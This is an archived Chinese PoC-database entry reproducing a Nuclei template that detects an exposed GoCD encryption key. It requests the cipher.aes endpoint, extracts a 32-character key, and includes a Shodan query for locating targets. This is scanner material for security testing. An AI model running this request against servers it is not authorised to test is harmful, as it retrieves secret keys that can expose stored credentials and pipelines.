---
title: 'gocd-encryption-key: GoCd Encryption Key'
cve: ''
severity: 低危
type: ''
vendor: thoughtworks
product: gocd
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gocd/gocd-encryption-key.yaml
biupoc_url: https://poc.biu.life/ti/IUMMk2omrTqfbcsLxlcV1iwobbiSOzZYgWfsyK2H5r6RAzrZCn3pLDqn7Of1wVNOzFPcVR0o92EB
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gocd/gocd-encryption-key.yaml
- https://github.com/gocd/gocd/security/advisories/GHSA-f9qg-xcxq-cgv9
- https://docs.gocd.org/current/configuration/secrets_management.html
- https://api.gocd.org/current/
- https://docs.gocd.org/current/configuration/configuration_reference.html
---

# gocd-encryption-key: GoCd Encryption Key

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IUMMk2omrTqfbcsLxlcV1iwobbiSOzZYgWfsyK2H5r6RAzrZCn3pLDqn7Of1wVNOzFPcVR0o92EB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：gocd
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GoCd Encryption Key is exposed.

## PoC

```yaml
id: gocd-encryption-key

info:
  name: GoCd Encryption Key
  author: dhiyaneshDk
  severity: low
  description: GoCd Encryption Key is exposed.
  reference:
    - https://attackerkb.com/assessments/9101a539-4c6e-4638-a2ec-12080b7e3b50
    - https://blog.sonarsource.com/gocd-pre-auth-pipeline-takeover
    - https://twitter.com/wvuuuuuuuuuuuuu/status/1456316586831323140
  classification:
    cpe: cpe:2.3:a:thoughtworks:gocd:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: thoughtworks
    product: gocd
    shodan-query: http.title:"Create a pipeline - Go" html:"GoCD Version"
  tags: go,gocd,exposure,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/go/add-on/business-continuity/api/cipher.aes"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: regex
        regex:
          - "([a-z0-9]){32}"

      - type: word
        part: header
        words:
          - "text/plain"

    extractors:
      - type: regex
        regex:
          - "([a-z0-9]){32}"
# digest: 490a004630440220430ebc1e9681c84a0dd0b760d23703a90ded3004b1c673146994f6933fef52ae022075163d88466410da0cd1837307f1cefec5ba7879401107ffa809f5846ae59569:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gocd-encryption-key-gocd-encryption-key.yaml`](../../pocs/2025/2025_gocd-encryption-key-gocd-encryption-key.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gocd/gocd-encryption-key.yaml
- https://github.com/gocd/gocd/security/advisories/GHSA-f9qg-xcxq-cgv9
- https://docs.gocd.org/current/configuration/secrets_management.html
- https://api.gocd.org/current/
- https://docs.gocd.org/current/configuration/configuration_reference.html
